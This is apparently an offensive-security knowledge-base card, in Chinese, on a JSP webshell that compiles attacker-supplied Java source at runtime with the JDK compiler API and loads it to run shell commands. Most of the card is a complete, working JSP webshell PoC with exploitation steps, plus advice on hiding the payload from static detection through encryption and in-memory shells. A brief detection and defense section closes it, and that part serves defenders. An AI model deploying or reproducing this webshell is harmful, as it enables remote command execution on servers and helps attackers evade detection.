---
id: web-java-rce-jsp-javac-runtime-compile-class-webshell
title: JSP 无文件 webshell：运行时用 ToolProvider/JavaCompiler 把请求里的 Java 源码编译成 class，URLClassLoader 加载后执行命令
type: scenario
domain: web
path: web/java/rce
technique: jsp-javac-runtime-compile-class-webshell
tags:
- java
- jsp
- webshell
- javac
- compiler
- classloader
- reflect
- nofile
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-09'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1011
  verified_at: '2026-12-09T22:23:44+08:00'
  notes: 已对照原文核对（7393 第5节）：原文代码 ToolProvider.getSystemJavaCompiler + StandardJavaFileManager.getStandardFileManager + getTask().call() + Files.createTempDirectory + URLClassLoader(file:tmp).loadClass(newInstance)；恶意类构造器 Runtime.exec 后 throw Throwable 携带输出、JSP 以 e.getMessage() 回显，卡片逐点一致；PoC 为等价精简（省略 DiagnosticCollector，用 null 诊断）。路径 web/java/rce 合法、无来源字段。未验证点：原文仅实践于 JDK 环境，未讨论 JDK9+ 模块化；卡内 --add-modules 说法属推断，java.compiler 通常已在默认根模块中，建议按目标实测。dedup 候选（Nashorn BCEL 免杀、JSP 内存 Servlet、冰蝎字节码组装）均非 javac 运行期编译链。
url: /docs/web/java/rce/web-java-rce-jsp-javac-runtime-compile-class-webshell/
draft: false
kb_aliases:
- javac 动态编译 webshell
- ToolProvider.getSystemJavaCompiler webshell
- JavaCompiler getTask JSP
- 运行期编译 class 的命令执行马
- 源码即 payload 的 JSP webshell
---

## 一句话结论

JSP webshell 不再内置恶意字节码，而是在请求中把一段 Java 源码字符串交给 `ToolProvider.getSystemJavaCompiler()` 的 `JavaCompiler.getTask` 在运行期编成 `.class`，再用 `URLClassLoader` 从临时目录加载并实例化；被加载类的构造器执行 `Runtime.exec` 命令并把输出存进静态字段后抛出 `Throwable`，JSP 捕获后把 `getMessage()` 写回响应——源码以明文存在，便于编码/加密藏匿，落盘 class 是编译产物而非固定特征。

## 原理

- **编译器来源**：`javax.tools.ToolProvider.getSystemJavaCompiler()` 返回 JDK 自带的 `javac` 编译器（`com.sun.tools.javac`），无需外部进程；拿不到时返回 null。
- **内存/磁盘源码**：JSP 用 `StringBuilder` 拼出完整类源码（类名带随机数字避免冲突），`Files.write` 到临时目录；类里把命令参数拼进 `Runtime.getRuntime().exec(...)`。
- **编译**：`StandardJavaFileManager.getJavaFileObjects` 包装 `.java` 文件，`javaCompiler.getTask(null, fileManager, diagnostics, null, null, fileObjects).call()` 同步编译出 `.class`。
- **加载与执行**：`new URLClassLoader(new URL[]{new URL("file:" + tmpPath + File.separator)}).loadClass(...).newInstance()` 触发构造器；构造器把命令输出写进类的 `public static String result`，并 `throw new Throwable(输出)`。
- **结果回显**：JSP 捕获 `Throwable`，将 `e.getMessage()` 写进 `response.getOutputStream()`；相比直接 `exec` 取流回显，这种「field 寄存 + 异常携带」的方式把命令执行与结果返回拆开，便于把 exec 藏在构造器/静态块里。
- **规避点**：webshell 本体不含 `Runtime.exec` 与命令（源码是请求参数），静态检测只能看到编译器 API；源码可加密后运行时解密再编译。
- **限制**：按 JDK 文档 `ToolProvider` 主要面向桌面环境，服务器若只有 JRE（无 `javac`）或裁剪了 `com.sun.tools.javac`，`getSystemJavaCompiler()` 返回 null，链不可用。

## 触发条件

- 目标为 JSP 容器（Tomcat 等），webshell 已落地可执行。
- 运行环境是完整 JDK（含 javac，`ToolProvider.getSystemJavaCompiler()` 非 null）；JDK 8 及更早常见，纯 JRE 或精简镜像不满足。
- 临时目录可写，且允许 `URLClassLoader` 从 `file:` URL 加载本地 class。
- 攻击者可向 webshell 传命令参数（如 `?cmd=id`）。

## 利用步骤

1. 上传/投放不含恶意字节码的 javac 型 JSP 马（源码生成逻辑在 JSP 内）。
2. 请求 `shell.jsp?cmd=whoami`：JSP 把命令拼进 Java 源码写入临时目录并编译。
3. `URLClassLoader` 加载生成的类并调用无参构造器，构造器执行命令、把输出存进静态字段并抛出携带输出的 `Throwable`。
4. JSP 捕获异常，把 `e.getMessage()` 写回响应，得到命令输出。
5. 若需持久化/隐蔽，可把源码改为运行时解密（如 AES 解密请求中的密文源码再编译），webshell 文件本身只保留编译器调用骨架。

## PoC

```jsp
<%@ page import="javax.tools.*, java.nio.file.*, java.io.File, java.net.*, java.util.*" %>
<%
  String c = request.getParameter("cmd");
  String tmp = Files.createTempDirectory("x").toFile().getPath();
  JavaCompiler jc = ToolProvider.getSystemJavaCompiler();
  StandardJavaFileManager fm = jc.getStandardFileManager(null, Locale.CHINA, java.nio.charset.Charset.forName("utf-8"));
  int id = new Random().nextInt(10000000);
  StringBuilder sb = new StringBuilder()
    .append("public class X" + id + " { public static String result=\"\";\n")
    .append(" public X" + id + "() throws Throwable { StringBuilder b=new StringBuilder();\n")
    .append("  java.io.BufferedReader r=new java.io.BufferedReader(new java.io.InputStreamReader(")
    .append("   Runtime.getRuntime().exec(\"" + c + "\").getInputStream())); String l;\n")
    .append("  while((l=r.readLine())!=null){ b.append(l).append(\"\\n\"); } result=b.toString();\n")
    .append("  throw new Throwable(b.toString()); } }");
  Files.write(Paths.get(tmp + File.separator + "X" + id + ".java"), sb.toString().getBytes());
  jc.getTask(null, fm, null, null, null, fm.getJavaFileObjects(tmp + File.separator + "X" + id + ".java")).call();
  try {
    new URLClassLoader(new URL[]{new URL("file:" + tmp + File.separator)}).loadClass("X" + id).newInstance();
  } catch (Throwable e) {
    response.getOutputStream().write(e.getMessage().getBytes());
  }
%>
```

## 变体与关联

- 变体：源码字符串加密/编码（AES、Base64+异或）后放进请求或 webshell，运行时解密再编译，避免明文 `Runtime.exec` 出现在文件中。
- 变体：编译目标不直接执行命令，而是注册 Filter/Listener（内存马），或写入静态字段由后续请求触发。
- 关联：[[web-java-classloader-nashorn-scriptloader-installclass-webshell]]（同样以 Base64 字节码 + 特殊类加载器实现无文件加载，但字节码为预编译）；[[web-java-rce-methodaccessor-invoke-processimpl-reflection-bypass]]（同文另一条反射执行手法）。
- 边界：JRE-only、禁 `file:` URLClassLoader、临时目录不可写或 `Files.write` 被安全策略拦截时失效；JDK 9+ 模块化后 `ToolProvider` 仍可用但类路径需 `--add-modules` 相关模块。

## 检测与防御

- 检测：JSP 中出现 `ToolProvider.getSystemJavaCompiler`、`JavaCompiler.getTask`、`createTempDirectory` 与 `URLClassLoader` 组合；Web 进程创建 `javac`/调用编译 API；临时目录出现新 `.java/.class`；JSP 对 `Throwable` 只取 `getMessage` 回写响应的异常模式。
- 防御：生产环境使用 JRE/精简 JRE（移除 `com.sun.tools.javac`），或通过 SecurityManager/模块系统限制编译器 API；临时目录不可由 Web 用户写，禁止 `URLClassLoader` 加载 `file:` URL；上传目录禁止 JSP 执行、检测 webshell 特征并做文件完整性监控。
